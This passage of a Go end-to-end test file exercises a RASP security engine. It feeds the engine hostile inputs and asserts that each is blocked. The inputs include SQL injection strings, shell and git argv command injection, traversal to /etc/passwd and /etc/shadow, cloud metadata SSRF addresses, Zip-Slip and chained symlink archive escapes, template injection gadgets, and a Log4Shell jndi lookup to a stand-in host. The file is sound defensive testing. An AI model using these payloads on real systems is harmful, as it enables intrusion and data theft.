package rasp_test

import (
	"archive/tar"
	"archive/zip"
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/sha256"
	"database/sql"
	"database/sql/driver"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	rasp "xdr/planes/app/rasp-go"
	"xdr/planes/app/rasp-go/detectors"
	"xdr/planes/app/rasp-go/raspctx"
	"xdr/planes/app/rasp-go/sinks"
)

func newTestEngine(t *testing.T, cfg rasp.Config) *rasp.Engine {
	t.Helper()
	ctx := t.Context()
	eng, err := rasp.New(ctx, cfg)
	if err != nil {
		t.Fatalf("rasp.New failed: %v", err)
	}
	t.Cleanup(func() { _ = eng.Close(context.Background()) })
	return eng
}

func signDSSEPolicy(t *testing.T, priv ed25519.PrivateKey, version uint64, rawPolicy string) []byte {
	t.Helper()
	const payloadType = "application/vnd.xdr.policy-bundle.v1+json"
	pub := priv.Public().(ed25519.PublicKey)
	keyID := sha256.Sum256(pub)

	bundle, err := json.Marshal(map[string]any{
		"scope":          "fleet",
		"policy_kind":    "app_policy",
		"policy_version": version,
		"key_epoch":      1,
		"raw_policy":     rawPolicy,
	})
	if err != nil {
		t.Fatalf("marshal bundle: %v", err)
	}

	var pae bytes.Buffer
	pae.WriteString("DSSEv1 ")
	pae.WriteString(strconv.Itoa(len(payloadType)))
	pae.WriteByte(' ')
	pae.WriteString(payloadType)
	pae.WriteByte(' ')
	pae.WriteString(strconv.Itoa(len(bundle)))
	pae.WriteByte(' ')
	pae.Write(bundle)

	sig := ed25519.Sign(priv, pae.Bytes())
	doc, err := json.Marshal(map[string]any{
		"payloadType": payloadType,
		"payload":     base64.StdEncoding.EncodeToString(bundle),
		"signatures": []map[string]any{
			{
				"keyid": hex.EncodeToString(keyID[:]),
				"sig":   base64.StdEncoding.EncodeToString(sig),
			},
		},
	})
	if err != nil {
		t.Fatalf("marshal dsse: %v", err)
	}
	return doc
}

func TestEndToEndHTTPMiddlewareTraceparentCircuitIsolationAndSurgicalBlock(t *testing.T) {
	ctx := t.Context()
	eng := newTestEngine(t, rasp.Config{
		AgentID:     "e2e-http-1",
		ServiceName: "shop-api",
	})

	// 1. Validate W3C traceparent parser edge cases.
	tid, sid, ok := raspctx.ParseTraceparent("00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01")
	if !ok || tid != "4bf92f3577b34da6a3ce929d0e0e4736" || sid != "00f067aa0ba902b7" {
		t.Fatalf("ParseTraceparent valid failed: tid=%q sid=%q ok=%v", tid, sid, ok)
	}
	if _, _, ok := raspctx.ParseTraceparent("00-00000000000000000000000000000000-00f067aa0ba902b7-01"); ok {
		t.Fatalf("ParseTraceparent must reject all-zero trace-id")
	}
	if _, _, ok := raspctx.ParseTraceparent("ff-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01"); ok {
		t.Fatalf("ParseTraceparent must reject version ff")
	}

	var capturedBody string
	var capturedScope *raspctx.RequestScope

	handler := eng.Middleware()(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		capturedBody = string(body)
		capturedScope = raspctx.FromContext(r.Context())

		if q := r.URL.Query().Get("sql"); q != "" {
			if err := sinks.CheckSQL(r.Context(), eng, raspctx.SQLDialectPostgres, "SELECT * FROM items WHERE id = "+q, false); err != nil {
				// Simulate surgical panic-abort from woven code recovered by raspctx.Middleware.
				panic(err)
			}
		}
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("ok"))
	}))

	// 2. Normal JSON POST request preserves r.Body and extracts params + traceparent.
	req := httptest.NewRequest(http.MethodPost, "/api/orders?sku=widget-9", strings.NewReader(`{"note":"fast-shipping"}`))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Traceparent", "00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01")
	req.Header.Set("X-Forwarded-For", "198.51.100.7, 10.0.0.1")
	rr := httptest.NewRecorder()
	handler.ServeHTTP(rr, req)

	if rr.Code != http.StatusOK {
		t.Fatalf("expected 200 OK, got %d (%s)", rr.Code, rr.Body.String())
	}
	if capturedBody != `{"note":"fast-shipping"}` {
		t.Fatalf("request body was not restored losslessly: got %q", capturedBody)
	}
	if capturedScope == nil ||
		capturedScope.TraceID != "4bf92f3577b34da6a3ce929d0e0e4736" ||
		capturedScope.ClientIP != "192.0.2.1" ||
		capturedScope.PeerIP != "192.0.2.1" {
		t.Fatalf("unexpected extracted RequestScope (must refuse spoofed XFF without TrustedProxies): %+v", capturedScope)
	}

	// 3. Surgical 403 block on SQL injection inside handler (no server crash).
	sqliReq := httptest.NewRequest(http.MethodGet, "/api/orders?sql=1+OR+1%3D1+--", nil)
	sqliRR := httptest.NewRecorder()
	handler.ServeHTTP(sqliRR, sqliReq)
	if sqliRR.Code != http.StatusForbidden {
		t.Fatalf("expected HTTP 403 surgical block, got %d (%s)", sqliRR.Code, sqliRR.Body.String())
	}
	if sqliRR.Header().Get("X-XDR-RASP-Action") != "block_request" {
		t.Fatalf("unexpected X-XDR-RASP-Action header: %q", sqliRR.Header().Get("X-XDR-RASP-Action"))
	}

	// 4. Workload 503 circuit isolation blocks before handler executes.
	if err := eng.SetWorkloadIsolation(ctx, true); err != nil {
		t.Fatalf("SetWorkloadIsolation(true): %v", err)
	}
	isoReq := httptest.NewRequest(http.MethodGet, "/api/orders", nil)
	isoRR := httptest.NewRecorder()
	handler.ServeHTTP(isoRR, isoReq)
	if isoRR.Code != http.StatusServiceUnavailable {
		t.Fatalf("expected HTTP 503 during circuit isolation, got %d (%s)", isoRR.Code, isoRR.Body.String())
	}
	if isoRR.Header().Get("X-XDR-RASP-Action") != "circuit_isolated" {
		t.Fatalf("unexpected header: %q", isoRR.Header().Get("X-XDR-RASP-Action"))
	}

	// 5. Disable isolation -> traffic flows again.
	if err := eng.SetWorkloadIsolation(ctx, false); err != nil {
		t.Fatalf("SetWorkloadIsolation(false): %v", err)
	}
	okRR := httptest.NewRecorder()
	handler.ServeHTTP(okRR, httptest.NewRequest(http.MethodGet, "/api/orders", nil))
	if okRR.Code != http.StatusOK {
		t.Fatalf("expected HTTP 200 after lifting isolation, got %d", okRR.Code)
	}
}

func TestEndToEndSQLFastPathInjectionOrderByAndDriverWrapper(t *testing.T) {
	ctx := t.Context()
	eng := newTestEngine(t, rasp.Config{ServiceName: "sql-svc"})

	// 1. Verify O(1) pure-Go parameterized fast-path skips Wasm completely.
	reqCtx := raspctx.WithRequestScope(ctx, &raspctx.RequestScope{
		RequestID:   "sql-fast-1",
		Route:       "/users",
		ParamValues: []string{"alice@example.com"},
	})
	hitsBefore := sinks.FastPathHits.Load()
	snapBefore, err := eng.Health(ctx)
	if err != nil {
		t.Fatalf("Health before: %v", err)
	}

	if err := sinks.CheckSQL(reqCtx, eng, raspctx.SQLDialectPostgres, "SELECT id, name FROM users WHERE email = $1", true); err != nil {
		t.Fatalf("clean parameterized query should pass: %v", err)
	}

	hitsAfter := sinks.FastPathHits.Load()
	snapAfter, err := eng.Health(ctx)
	if err != nil {
		t.Fatalf("Health after: %v", err)
	}
	if hitsAfter != hitsBefore+1 {
		t.Fatalf("FastPathHits did not increment: before=%d after=%d", hitsBefore, hitsAfter)
	}
	if snapAfter.TotalEvaluations != snapBefore.TotalEvaluations {
		t.Fatalf("fast-path unexpectedly invoked Wasm! evals before=%d after=%d", snapBefore.TotalEvaluations, snapAfter.TotalEvaluations)
	}

	// 2. Parameterized query with SQL comment marker `--` MUST bypass fast-path and enter Wasm.
	hitsBeforeComment := sinks.FastPathHits.Load()
	commentCtx := raspctx.WithRequestScope(ctx, &raspctx.RequestScope{
		RequestID:   "sql-comment-1",
		ParamValues: []string{"1 OR 1=1 --"},
	})
	err = sinks.CheckSQL(commentCtx, eng, raspctx.SQLDialectMySQL, "SELECT * FROM users WHERE id = 1 OR 1=1 -- AND active = ?", true)
	if !raspctx.IsBlocked(err) {
		t.Fatalf("expected SQLi with comment marker to bypass fast-path and block, got err=%v", err)
	}
	if sinks.FastPathHits.Load() != hitsBeforeComment {
		t.Fatalf("commented query must not increment FastPathHits")
	}

	// 3. ORDER BY identifier guard: safe column allowed, expression injection blocked.
	safeOrderCtx := raspctx.WithRequestScope(ctx, &raspctx.RequestScope{
		RequestID:   "sql-order-safe",
		ParamValues: []string{"created_at DESC"},
	})
	if err := sinks.CheckSQL(safeOrderCtx, eng, raspctx.SQLDialectPostgres, "SELECT id FROM orders ORDER BY created_at DESC", false); err != nil {
		t.Fatalf("safe ORDER BY column should be allowed, got: %v", err)
	}

	badOrderCtx := raspctx.WithRequestScope(ctx, &raspctx.RequestScope{
		RequestID:   "sql-order-bad",
		ParamValues: []string{"(CASE WHEN (1=1) THEN id ELSE total END)"},
	})
	err = sinks.CheckSQL(badOrderCtx, eng, raspctx.SQLDialectPostgres, "SELECT id FROM orders ORDER BY (CASE WHEN (1=1) THEN id ELSE total END)", false)
	if !raspctx.IsBlocked(err) {
		t.Fatalf("expected ORDER BY injection to be blocked, got err=%v", err)
	}

	// 4. End-to-end database/sql driver wrapper using a fake in-memory driver.
	fakeDrv := &fakeSQLDriver{}
	db := sql.OpenDB(sinks.WrapConnector(&fakeSQLConnector{drv: fakeDrv}, eng, raspctx.SQLDialectPostgres))
	defer func() { _ = db.Close() }()

	// Safe parameterized query hits fast-path and executes on underlying driver.
	hitsBeforeDB := sinks.FastPathHits.Load()
	rows, err := db.QueryContext(reqCtx, "SELECT id FROM users WHERE email = $1", "alice@example.com")
	if err != nil {
		t.Fatalf("safe db.QueryContext failed: %v", err)
	}
	_ = rows.Close()
	if sinks.FastPathHits.Load() != hitsBeforeDB+1 {
		t.Fatalf("expected database/sql wrapped parameterized query to hit FastPathHits")
	}
	if fakeDrv.execCount.Load() != 1 {
		t.Fatalf("expected underlying driver to execute safe query once, got %d", fakeDrv.execCount.Load())
	}

	// Tainted unparameterized SQLi MUST be blocked BEFORE reaching the underlying driver.
	taintedCtx := raspctx.WithRequestScope(ctx, &raspctx.RequestScope{
		RequestID:   "sql-drv-sqli",
		ParamValues: []string{"' OR '1'='1"},
	})
	_, err = db.QueryContext(taintedCtx, "SELECT id FROM users WHERE name = '' OR '1'='1'")
	if !raspctx.IsBlocked(err) {
		t.Fatalf("expected wrapped database/sql driver to block SQLi, got err=%v", err)
	}
	if fakeDrv.execCount.Load() != 1 {
		t.Fatalf("blocked query must never reach underlying SQL driver; execCount=%d", fakeDrv.execCount.Load())
	}
}

func TestEndToEndCommandExecAndFileAccessSinks(t *testing.T) {
	ctx := t.Context()
	eng := newTestEngine(t, rasp.Config{ServiceName: "ops-svc"})

	// 1. CommandContext: tainted shell injection blocked.
	shellCtx := raspctx.WithRequestScope(ctx, &raspctx.RequestScope{
		RequestID:   "cmd-1",
		ParamValues: []string{"foo; id"},
	})
	if _, err := sinks.CommandContext(shellCtx, eng, "sh", "-c", "echo foo; id"); !raspctx.IsBlocked(err) {
		t.Fatalf("expected shell injection to be blocked, got err=%v", err)
	}

	// 2. CommandContext: direct execve argv[] flag injection (`git --upload-pack=...`) blocked.
	argvCtx := raspctx.WithRequestScope(ctx, &raspctx.RequestScope{
		RequestID:   "cmd-2",
		ParamValues: []string{"--upload-pack=sh -c id"},
	})
	if _, err := sinks.CommandContext(argvCtx, eng, "git", "ls-remote", "--upload-pack=sh -c id", "https://example.com/repo.git"); !raspctx.IsBlocked(err) {
		t.Fatalf("expected git argv[] flag injection to be blocked, got err=%v", err)
	}

	// 3. Safe command allowed.
	cmd, err := sinks.CommandContext(ctx, eng, "echo", "hello")
	if err != nil || cmd == nil {
		t.Fatalf("safe command should be allowed, cmd=%v err=%v", cmd, err)
	}

	// 4. FileAccess: safe temp file allowed; traversal & /etc/shadow blocked.
	safeFile := filepath.Join(t.TempDir(), "greeting.txt")
	if err := os.WriteFile(safeFile, []byte("hello"), 0o600); err != nil {
		t.Fatalf("write safe temp file: %v", err)
	}
	data, err := sinks.ReadFile(ctx, eng, safeFile)
	if err != nil || string(data) != "hello" {
		t.Fatalf("safe ReadFile failed: data=%q err=%v", string(data), err)
	}

	travCtx := raspctx.WithRequestScope(ctx, &raspctx.RequestScope{
		RequestID:   "fs-1",
		ParamValues: []string{"../../../../etc/passwd"},
	})
	if _, err := sinks.Open(travCtx, eng, "/var/www/uploads/../../../../etc/passwd"); !raspctx.IsBlocked(err) {
		t.Fatalf("expected path traversal to be blocked, got err=%v", err)
	}

	shadowCtx := raspctx.WithRequestScope(ctx, &raspctx.RequestScope{
		RequestID: "fs-2",
	})
	if _, err := sinks.OpenFile(shadowCtx, eng, "/etc/shadow", os.O_RDONLY, 0); !raspctx.IsBlocked(err) {
		t.Fatalf("expected /etc/shadow access to be blocked, got err=%v", err)
	}

	// Untainted in-request SDK credential read (e.g. ~/.aws/credentials) audits in compatible
	// mode rather than false-positive blocking (REV-H16).
	sdkCredPath := filepath.Join(t.TempDir(), ".aws", "credentials")
	if _, err := sinks.OpenFile(shadowCtx, eng, sdkCredPath, os.O_RDONLY, 0); raspctx.IsBlocked(err) {
		t.Fatalf("expected untainted in-request SDK credential read to audit (not block) in compatible mode, got err=%v", err)
	}
}

func TestEndToEndPostDNSSSRFSafeDialerAndHTTPClient(t *testing.T) {
	ctx := t.Context()
	eng := newTestEngine(t, rasp.Config{ServiceName: "webhook-svc"})

	// Start a real loopback TCP listener to prove net.Dialer.Control blocks BEFORE connect()!
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen loopback: %v", err)
	}
	defer func() { _ = ln.Close() }()

	var accepted atomic.Int32
	go func() {
		for {
			c, err := ln.Accept()
			if err != nil {
				return
			}
			accepted.Add(1)
			_ = c.Close()
		}
	}()

	reqCtx := raspctx.WithRequestScope(ctx, &raspctx.RequestScope{
		RequestID: "ssrf-1",
		Route:     "/webhooks/test",
	})

	// 1. SafeDialer dialing localhost -> DNS resolves to 127.0.0.1 -> Control blocks BEFORE connect(2)!
	dialer := detectors.SafeDialer(eng, reqCtx, detectors.WithDialTimeout(2*time.Second))
	conn, err := dialer.DialContext(reqCtx, "tcp", ln.Addr().String())
	if conn != nil {
		_ = conn.Close()
	}
	if !raspctx.IsBlocked(err) {
		t.Fatalf("expected SafeDialer to block loopback connect via Control hook, got err=%v", err)
	}
	if be, ok := raspctx.AsBlocked(err); !ok || be.Verdict.RuleID != "ssrf.loopback" {
		t.Fatalf("expected ssrf.loopback BlockedError, got %+v", err)
	}
	if accepted.Load() != 0 {
		t.Fatalf("blocked dial must NEVER reach listener accept(); accepted=%d", accepted.Load())
	}

	// 2. Cloud IMDS 169.254.169.254:80 blocked immediately inside Control before SYN leaves host.
	conn, err = dialer.DialContext(reqCtx, "tcp", "169.254.169.254:80")
	if conn != nil {
		_ = conn.Close()
	}
	if !raspctx.IsBlocked(err) {
		t.Fatalf("expected IMDS 169.254.169.254:80 to be blocked, got err=%v", err)
	}
	if be, ok := raspctx.AsBlocked(err); !ok || be.Verdict.RuleID != "ssrf.cloud_imds" {
		t.Fatalf("expected ssrf.cloud_imds BlockedError, got %+v", err)
	}

	// 3. IPv4-mapped IPv6 IMDS bypass [::ffff:169.254.169.254] blocked.
	if err := detectors.CheckSSRF(reqCtx, eng, "http://evil.example", []string{"::ffff:169.254.169.254"}, 80); !raspctx.IsBlocked(err) {
		t.Fatalf("expected IPv4-mapped IPv6 IMDS bypass to be blocked, got err=%v", err)
	}

	// 4. SafeHTTPClient blocks cloud metadata hostname pre-DNS.
	client := detectors.SafeHTTPClient(eng)
	httpReq, _ := http.NewRequestWithContext(reqCtx, http.MethodGet, "http://metadata.google.internal/computeMetadata/v1/", nil)
	resp, err := client.Do(httpReq)
	if resp != nil {
		_ = resp.Body.Close()
	}
	if !raspctx.IsBlocked(err) {
		t.Fatalf("expected SafeHTTPClient to block metadata.google.internal, got err=%v", err)
	}
}

func TestEndToEndArchiveZipSlipAndSymlinkEscape(t *testing.T) {
	ctx := t.Context()
	eng := newTestEngine(t, rasp.Config{ServiceName: "upload-svc"})
	reqCtx := raspctx.WithRequestScope(ctx, &raspctx.RequestScope{RequestID: "arc-1", Route: "/upload"})

	// 1. Benign ZIP extracts cleanly.
	safeZip := buildZipFile(t, []zipEntry{
		{name: "docs/readme.txt", body: "hello-zip", mode: 0o644},
	})
	safeDest := filepath.Join(t.TempDir(), "safe-zip")
	if err := detectors.SafeExtractZip(reqCtx, eng, safeZip, safeDest); err != nil {
		t.Fatalf("benign SafeExtractZip failed: %v", err)
	}
	got, err := os.ReadFile(filepath.Join(safeDest, "docs/readme.txt"))
	if err != nil || string(got) != "hello-zip" {
		t.Fatalf("unexpected extracted zip content: %q err=%v", string(got), err)
	}

	// 2. Zip-Slip (`../../pwned.txt`) blocked.
	slipZip := buildZipFile(t, []zipEntry{
		{name: "../../pwned.txt", body: "evil", mode: 0o644},
	})
	slipDest := filepath.Join(t.TempDir(), "nested", "extract")
	if err := detectors.SafeExtractZip(reqCtx, eng, slipZip, slipDest); !raspctx.IsBlocked(err) {
		t.Fatalf("expected Zip-Slip to be blocked, got err=%v", err)
	}
	if _, err := os.Stat(filepath.Join(filepath.Dir(filepath.Dir(slipDest)), "pwned.txt")); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("Zip-Slip wrote file outside extraction root!")
	}

	// 3. Zip symlink escape (`link -> /etc/passwd`) blocked.
	symZip := buildZipFile(t, []zipEntry{
		{name: "leak", body: "/etc/passwd", mode: os.ModeSymlink | 0o777},
	})
	if err := detectors.SafeExtractZip(reqCtx, eng, symZip, filepath.Join(t.TempDir(), "sym-zip")); !raspctx.IsBlocked(err) {
		t.Fatalf("expected Zip symlink escape to be blocked, got err=%v", err)
	}

	// 4. Benign TAR extracts cleanly.
	safeTar := buildTarBytes(t, []tarEntry{
		{name: "a/b.txt", body: "hello-tar", typeflag: tar.TypeReg, mode: 0o644},
	})
	safeTarDest := filepath.Join(t.TempDir(), "safe-tar")
	if err := detectors.SafeExtractTar(reqCtx, eng, bytes.NewReader(safeTar), safeTarDest); err != nil {
		t.Fatalf("benign SafeExtractTar failed: %v", err)
	}
	gotTar, err := os.ReadFile(filepath.Join(safeTarDest, "a/b.txt"))
	if err != nil || string(gotTar) != "hello-tar" {
		t.Fatalf("unexpected extracted tar content: %q err=%v", string(gotTar), err)
	}

	// 5. Tar Zip-Slip (`../escape.txt`) blocked.
	slipTar := buildTarBytes(t, []tarEntry{
		{name: "../escape.txt", body: "bad", typeflag: tar.TypeReg, mode: 0o644},
	})
	if err := detectors.SafeExtractTar(reqCtx, eng, bytes.NewReader(slipTar), filepath.Join(t.TempDir(), "slip-tar")); !raspctx.IsBlocked(err) {
		t.Fatalf("expected Tar traversal to be blocked, got err=%v", err)
	}

	// 6. Tar symlink escape (`sub -> ../../../tmp`) blocked.
	symTar := buildTarBytes(t, []tarEntry{
		{name: "sub", linkname: "../../../tmp", typeflag: tar.TypeSymlink, mode: 0o777},
		{name: "sub/evil.txt", body: "pwn", typeflag: tar.TypeReg, mode: 0o644},
	})
	if err := detectors.SafeExtractTar(reqCtx, eng, bytes.NewReader(symTar), filepath.Join(t.TempDir(), "sym-tar")); !raspctx.IsBlocked(err) {
		t.Fatalf("expected Tar symlink escape to be blocked, got err=%v", err)
	}
}

func TestEndToEndTemplateSSTIAndVMDetectionTelemetry(t *testing.T) {
	ctx := t.Context()
	eng := newTestEngine(t, rasp.Config{ServiceName: "render-svc"})
	reqCtx := raspctx.WithRequestScope(ctx, &raspctx.RequestScope{
		RequestID:   "tmpl-1",
		Route:       "/render",
		ParamValues: []string{"{{ .Title }}"},
	})

	// 1. Safe template allowed and renders cleanly.
	tmpl, err := detectors.SafeParseTextTemplate(ctx, eng, "welcome", "Hello, {{ .Name }} (#{{ .Count }})", nil)
	if err != nil {
		t.Fatalf("safe template should pass: %v", err)
	}
	var rendered bytes.Buffer
	if err := tmpl.Execute(&rendered, map[string]any{"Name": "Gopher", "Count": 7}); err != nil {
		t.Fatalf("execute safe template: %v", err)
	}
	if rendered.String() != "Hello, Gopher (#7)" {
		t.Fatalf("unexpected rendered output: %q", rendered.String())
	}

	// 2. Dangerous `call` SSTI gadget blocked.
	if err := detectors.CheckTemplate(reqCtx, eng, `{{ call .Exec "id" }}`); !raspctx.IsBlocked(err) {
		t.Fatalf("expected `call` SSTI gadget to be blocked, got err=%v", err)
	}

	// 3. Dangerous reflection method traversal blocked.
	if err := detectors.CheckTemplate(reqCtx, eng, `{{ .User.MethodByName "Shell" }}`); !raspctx.IsBlocked(err) {
		t.Fatalf("expected MethodByName SSTI to be blocked, got err=%v", err)
	}

	// 4. Sensitive secret field traversal blocked.
	if err := detectors.CheckTemplate(reqCtx, eng, `{{ .App.SecretKey }}`); !raspctx.IsBlocked(err) {
		t.Fatalf("expected sensitive SecretKey traversal to be blocked, got err=%v", err)
	}

	// 5. Tainted user template delimiter injection blocked.
	if err := detectors.CheckTemplate(reqCtx, eng, `Greeting: {{ .Title }}`); !raspctx.IsBlocked(err) {
		t.Fatalf("expected tainted template action injection to be blocked, got err=%v", err)
	}

	// 6. Verify OCSF JSONL telemetry recorded IOA-APP-GO-VM01.
	jsonl, err := eng.PopEventsJSONL(ctx, 32)
	if err != nil {
		t.Fatalf("PopEventsJSONL failed: %v", err)
	}
	if !strings.Contains(jsonl, "IOA-APP-GO-VM01") {
		t.Fatalf("expected OCSF JSONL to contain IOA-APP-GO-VM01, got:\n%s", jsonl)
	}
}

func TestEndToEndDSSEVirtualPatchAndObserveOnlyHotReload(t *testing.T) {
	ctx := t.Context()

	seed := bytes.Repeat([]byte{0x77}, ed25519.SeedSize)
	priv := ed25519.NewKeyFromSeed(seed)
	pub := priv.Public().(ed25519.PublicKey)

	trustJSON, _ := json.Marshal(map[string]any{
		"policy_signer": map[string]any{
			"pubkey":              hex.EncodeToString(pub),
			"key_epoch":           1,
			"min_valid_key_epoch": 1,
		},
	})

	eng := newTestEngine(t, rasp.Config{
		AgentID:        "e2e-vpatch-1",
		ServiceName:    "gateway",
		TrustStateJSON: string(trustJSON),
	})

	// Apply signed v2 policy with an entry virtual patch blocking `${jndi:` on `/admin`.
	v2Policy := `{
		"version": 2,
		"mode": "compatible",
		"virtual_patches": [{
			"id": "vp.log4shell.entry",
			"ioa_id": "IOA-APP-VP-001",
			"enabled": true,
			"route_prefix": "/admin",
			"targets": ["query", "header", "param"],
			"literals": ["${jndi:"],
			"block_in_compatible": true,
			"http_status": 403
		}]
	}`
	if err := eng.ApplyPolicyDSSE(ctx, signDSSEPolicy(t, priv, 2, v2Policy), nil); err != nil {
		t.Fatalf("ApplyPolicyDSSE v2 failed: %v", err)
	}

	handler := eng.Middleware()(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
	}))

	// Matching request blocked at middleware entry with HTTP 403.
	req := httptest.NewRequest(http.MethodGet, "/admin/login?q=${jndi:ldap://evil/a}", nil)
	rr := httptest.NewRecorder()
	handler.ServeHTTP(rr, req)
	if rr.Code != http.StatusForbidden {
		t.Fatalf("expected virtual patch HTTP 403, got %d (%s)", rr.Code, rr.Body.String())
	}

	// Hot-reload signed v3 policy switching to observe_only -> same request allowed (200) and audited.
	v3Policy := strings.Replace(v2Policy, `"mode": "compatible"`, `"mode": "observe_only"`, 1)
	v3Policy = strings.Replace(v3Policy, `"version": 2`, `"version": 3`, 1)
	if err := eng.ApplyPolicyDSSE(ctx, signDSSEPolicy(t, priv, 3, v3Policy), nil); err != nil {
		t.Fatalf("ApplyPolicyDSSE v3 failed: %v", err)
	}

	rrObs := httptest.NewRecorder()
	handler.ServeHTTP(rrObs, httptest.NewRequest(http.MethodGet, "/admin/login?q=${jndi:ldap://evil/a}", nil))
	if rrObs.Code != http.StatusOK {
		t.Fatalf("expected HTTP 200 in observe_only mode, got %d", rrObs.Code)
	}
}

func TestEndToEndRawInvalidUTF8HeaderIsolationAndSQLi(t *testing.T) {
	ctx := t.Context()
	eng := newTestEngine(t, rasp.Config{
		AgentID:     "e2e-utf8-1",
		ServiceName: "utf8-http-svc",
	})

	handler := eng.Middleware()(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if q := r.URL.Query().Get("sql"); q != "" {
			if err := sinks.CheckSQL(r.Context(), eng, raspctx.SQLDialectPostgres, "SELECT * FROM users WHERE id = "+q, false); err != nil {
				panic(err)
			}
		}
		w.WriteHeader(http.StatusOK)
	}))

	// 1. Raw \xff byte in HTTP header under SetWorkloadIsolation(true) MUST still return HTTP 503.
	if err := eng.SetWorkloadIsolation(ctx, true); err != nil {
		t.Fatalf("SetWorkloadIsolation(true): %v", err)
	}
	isoReq := httptest.NewRequest(http.MethodGet, "/api/health", nil)
	isoReq.Header["X-Invalid-Utf8"] = []string{"bad\xffbyte"}
	isoRR := httptest.NewRecorder()
	handler.ServeHTTP(isoRR, isoReq)
	if isoRR.Code != http.StatusServiceUnavailable {
		t.Fatalf("raw \\xff header bypassed 503 circuit isolation! got status=%d body=%s", isoRR.Code, isoRR.Body.String())
	}

	// 2. Raw \xff byte in HTTP header under SQLi MUST still return HTTP 403.
	if err := eng.SetWorkloadIsolation(ctx, false); err != nil {
		t.Fatalf("SetWorkloadIsolation(false): %v", err)
	}
	sqliReq := httptest.NewRequest(http.MethodGet, "/api/items?sql=1+OR+1%3D1+--", nil)
	sqliReq.Header["X-Invalid-Utf8"] = []string{"bad\xffbyte"}
	sqliRR := httptest.NewRecorder()
	handler.ServeHTTP(sqliRR, sqliReq)
	if sqliRR.Code != http.StatusForbidden {
		t.Fatalf("raw \\xff header bypassed SQLi block! got status=%d body=%s", sqliRR.Code, sqliRR.Body.String())
	}
}

func TestEndToEndArchiveChainedSymlinkEscapeTarAndZip(t *testing.T) {
	ctx := t.Context()
	eng := newTestEngine(t, rasp.Config{ServiceName: "archive-chain-svc"})
	reqCtx := raspctx.WithRequestScope(ctx, &raspctx.RequestScope{RequestID: "arc-chain-1", Route: "/extract"})

	outerDir := t.TempDir()
	outsideFile := filepath.Join(outerDir, "outside.txt")
	if err := os.WriteFile(outsideFile, []byte("UNTOUCHED"), 0o600); err != nil {
		t.Fatalf("write outside.txt: %v", err)
	}
	// Nest extraction root 2 levels beneath outerDir so `d1/d2/up -> ../..` reaches destDir,
	// and `esc -> d1/d2/up/../../outside.txt` resolves to outerDir/outside.txt.
	tarDest := filepath.Join(outerDir, "a", "b", "tar-extract")
	zipDest := filepath.Join(outerDir, "a", "b", "zip-extract")

	// 1. Chained relative symlink escape in TAR -> MUST be blocked & outside.txt untouched.
	chainedTar := buildTarBytes(t, []tarEntry{
		{name: "d1/d2", typeflag: tar.TypeDir, mode: 0o755},
		{name: "d1/d2/up", linkname: "../..", typeflag: tar.TypeSymlink, mode: 0o777},
		{name: "esc", linkname: "d1/d2/up/../../outside.txt", typeflag: tar.TypeSymlink, mode: 0o777},
		{name: "esc", body: "PWNED_TAR", typeflag: tar.TypeReg, mode: 0o644},
	})
	if err := detectors.SafeExtractTar(reqCtx, eng, bytes.NewReader(chainedTar), tarDest); !raspctx.IsBlocked(err) {
		t.Fatalf("expected chained TAR symlink escape to be blocked, got err=%v", err)
	}
	if got, err := os.ReadFile(outsideFile); err != nil || string(got) != "UNTOUCHED" {
		t.Fatalf("TAR chained symlink escaped and modified outside.txt! got=%q err=%v", string(got), err)
	}

	// 2. Hardlink in TAR -> MUST be refused.
	hardlinkTar := buildTarBytes(t, []tarEntry{
		{name: "legit.txt", body: "ok", typeflag: tar.TypeReg, mode: 0o644},
		{name: "hl.txt", linkname: "legit.txt", typeflag: tar.TypeLink, mode: 0o644},
	})
	if err := detectors.SafeExtractTar(reqCtx, eng, bytes.NewReader(hardlinkTar), filepath.Join(outerDir, "hl-tar")); !raspctx.IsBlocked(err) {
		t.Fatalf("expected TAR hardlink entry to be blocked, got err=%v", err)
	}

	// 3. Chained relative symlink escape in ZIP -> MUST be blocked & outside.txt untouched.
	chainedZip := buildZipFile(t, []zipEntry{
		{name: "d1/d2/up", body: "../..", mode: os.ModeSymlink | 0o777},
		{name: "esc", body: "d1/d2/up/../../outside.txt", mode: os.ModeSymlink | 0o777},
		{name: "esc", body: "PWNED_ZIP", mode: 0o644},
	})
	if err := detectors.SafeExtractZip(reqCtx, eng, chainedZip, zipDest); !raspctx.IsBlocked(err) {
		t.Fatalf("expected chained ZIP symlink escape to be blocked, got err=%v", err)
	}
	if got, err := os.ReadFile(outsideFile); err != nil || string(got) != "UNTOUCHED" {
		t.Fatalf("ZIP chained symlink escaped and modified outside.txt! got=%q err=%v", string(got), err)
	}

	// 4. Even if chained symlinks were pre-planted inside destDir on disk before extraction,
	// os.OpenRoot + Lstat + O_NOFOLLOW MUST block regular-file write through `esc` for both TAR and ZIP.
	prePlantedDir := filepath.Join(outerDir, "a", "b", "preplanted")
	if err := os.MkdirAll(filepath.Join(prePlantedDir, "d1", "d2"), 0o750); err != nil {
		t.Fatalf("mkdir preplanted: %v", err)
	}
	if err := os.Symlink("../..", filepath.Join(prePlantedDir, "d1", "d2", "up")); err != nil {
		t.Fatalf("plant up symlink: %v", err)
	}
	if err := os.Symlink("d1/d2/up/../../outside.txt", filepath.Join(prePlantedDir, "esc")); err != nil {
		t.Fatalf("plant esc symlink: %v", err)
	}

	overwriteTar := buildTarBytes(t, []tarEntry{
		{name: "esc", body: "PWNED_PREPLANTED_TAR", typeflag: tar.TypeReg, mode: 0o644},
	})
	if err := detectors.SafeExtractTar(reqCtx, eng, bytes.NewReader(overwriteTar), prePlantedDir); !raspctx.IsBlocked(err) {
